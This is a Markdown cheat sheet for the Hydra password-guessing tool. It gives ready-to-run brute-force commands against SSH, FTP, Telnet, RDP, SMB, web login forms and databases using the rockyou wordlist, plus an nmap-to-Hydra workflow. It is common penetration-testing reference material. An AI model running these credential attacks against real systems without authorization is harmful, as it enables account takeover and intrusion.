

## Basic Syntax
```
hydra -l <username> -P <password_list> <protocol>://<target>
```
- `-l` → single username  
- `-L` → username list  
- `-p` → single password  
- `-P` → password list  
- `-s` → specify port (default = standard port)  
- `-V` → verbose (shows each attempt)  
- `-t` → number of parallel threads  

---

## Common Services

### SSH
```
hydra -l root -P rockyou.txt ssh://<target-ip>
```

### FTP
```
hydra -l admin -P rockyou.txt ftp://<target-ip>
```

### Telnet
```
hydra -l root -P rockyou.txt telnet://<target-ip>
```

### RDP
```
hydra -L users.txt -P rockyou.txt rdp://<target-ip>
```

### SMB
```
hydra -L users.txt -P passwords.txt smb://<target-ip>
```

---

## Web Logins

### HTTP POST Form
```
hydra -l admin -P rockyou.txt <target-ip> http-post-form "/login.php:username=^USER^&password=^PASS^:F=incorrect"
```
- Replace `F=incorrect` with the failure message on the page.  

### HTTP GET Form
```
hydra -l admin -P rockyou.txt <target-ip> http-get-form "/login.php:username=^USER^&password=^PASS^:F=Login failed"
```

### Basic Auth (HTTP)
```
hydra -l admin -P rockyou.txt <target-ip> http-get
```

---

## Databases

### MySQL
```
hydra -l root -P rockyou.txt mysql://<target-ip>
```

### PostgreSQL
```
hydra -l postgres -P rockyou.txt postgres://<target-ip>
```

---

## Extra Useful Flags
- `-o results.txt` → save results to file  
- `-f` → stop after first valid login  
- `-u` → try each username with all passwords before moving on  

---

## Example Workflow
1. Scan target services:
```
nmap -sV -p- <target-ip>
```
2. Pick an open service (e.g., SSH on port 22).  
3. Run Hydra with a wordlist:
```
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://<target-ip>
```
